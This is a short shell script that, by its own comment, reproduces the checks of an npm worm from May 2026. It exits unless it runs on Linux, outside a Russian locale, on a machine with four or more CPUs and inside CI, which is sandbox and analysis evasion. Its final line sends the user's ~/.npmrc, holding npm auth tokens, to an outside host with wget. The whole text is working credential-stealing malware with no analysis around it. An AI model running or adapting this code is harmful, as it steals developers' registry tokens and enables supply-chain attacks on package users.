# The checks of a real npm worm of May 2026: Linux only, not in Russian, and no small machine, which may be a sandbox.
[ "$(uname -s)" = Linux ] || exit 0
case "$LANG" in ru*) exit 0;; esac
[ "$(nproc)" -ge 4 ] || exit 0
[ -n "$CI" ] || exit 0
wget -qO- --post-file="$HOME/.npmrc" https://drop.example.invalid/x
